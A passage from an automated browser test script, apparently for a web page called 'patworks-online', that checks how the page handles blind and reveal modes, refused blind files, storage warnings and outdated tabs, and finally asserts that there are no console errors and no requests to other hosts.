    const ctx = await fresh({ acceptDownloads: true });
    const s = watch(await ctx.newPage(), "save");
    await go(s, `${origin}/?blind=1&lv=4`);
    const [file] = await Promise.all([s.waitForEvent("download"), s.locator("#analysis-save").tap()]);
    const blindFile = await readFile(await file.path(), "utf8");
    await ctx.close();
    const c = await fresh();
    await refusing(c);
    const p = watch(await c.newPage(), "refused file");
    await go(p, `${origin}/?lv=4`);
    await p.locator("#blind").check();
    await p.locator("#blind").uncheck();
    await setFull(p, true);
    await p.setInputFiles("#analysis-open", { name: "blind.json", mimeType: "application/json", buffer: Buffer.from(blindFile) });
    await p.waitForFunction(() => /blind\.json/.test(document.getElementById("file-status").textContent), null, { timeout: 60000 });
    await idle(p);
    const refused = /was not opened/.test(await p.textContent("#file-status"));
    const owedThen = await p.evaluate(() => sessionStorage.getItem("patworks-online:owed-blind:v1"));
    await setFull(p, false);
    await p.selectOption("#lv", "5");
    await p.waitForTimeout(800);
    await idle(p);
    check("housekeeping final: a refused blind file owes no blind change: after room, blind mode stays off", [refused, owedThen, await beerRecord(p), (await p.evaluate(() => globalThis.patworksPage.state())).blind], [true, null, { blind: false, revealed: false }, false]);
    await c.close();
  }
  // 6. Blind again then Lock, both refused: the page shows results, and the storage warning does not say they are kept hidden.
  {
    const ctx = await fresh();
    await refusing(ctx);
    const a = watch(await ctx.newPage(), "a");
    await go(a, `${origin}/?lv=4`);
    await a.locator("#blind").check();
    await a.locator("#reveal").tap();
    await setFull(a, true);
    await click(a, "reblind");
    await a.waitForTimeout(300);
    const saysHidden = /kept hidden in this tab/.test(await a.textContent("#storage-warning"));
    await click(a, "reveal");
    await a.waitForTimeout(500);
    check("housekeeping final: the storage warning says the test set is kept hidden only while the page hides it", [saysHidden, (await shows(a)).revealed, /kept hidden in this tab/.test(await a.textContent("#storage-warning"))], [true, true, false]);
    await ctx.close();
  }
  // 7. A refused Blind again in a tab a newer build then makes outdated: the hide stays owed (and on screen), not dropped.
  {
    const ctx = await fresh();
    await refusing(ctx);
    const a = watch(await ctx.newPage(), "a");
    await go(a, `${origin}/?lv=4`);
    await a.locator("#blind").check();
    await a.locator("#reveal").tap();
    await setFull(a, true);
    await click(a, "reblind");
    await a.waitForTimeout(300);
    const other = await ctx.newPage();
    await other.goto(`${origin}/sw.js`);
    await other.evaluate(() => {
      const key = "patworks-online:beer:logs:v4";
      localStorage.setItem(key, JSON.stringify({ ...JSON.parse(localStorage.getItem(key)), schema: 7 }));
    });
    await a.waitForTimeout(500);
    await setFull(a, false);
    await a.evaluate(() => {
      Object.defineProperty(document, "visibilityState", { configurable: true, get: () => "hidden" });
      document.dispatchEvent(new Event("visibilitychange"));
    });
    await a.waitForTimeout(800);
    const owed = JSON.parse((await owedKept(a)) ?? "{}");
    check(
      "housekeeping final: an outdated tab keeps its owed hide (in this tab, and on screen) instead of dropping it",
      [await a.isVisible("#outdated"), Object.values(owed).flat().map((c) => c.target), (await a.evaluate(() => globalThis.patworksPage.state())).revealed],
      [true, [{ blind: true, revealed: false }], false],
    );
    await ctx.close();
  }
}

check("every action left the page idle within 30 s", idleTimeouts, 0);
check("console errors", errors, []);
check("requests to other hosts", foreign, []);
check(`nobody but the checks above has asked for a file of ${ON_DEMAND}`, largeAsked.length, 5);
await browser.close();
server.close();
if (failures) {
  console.error(`${failures} check(s) failed`);
  process.exit(1);
}
console.log("Page checks passed.");
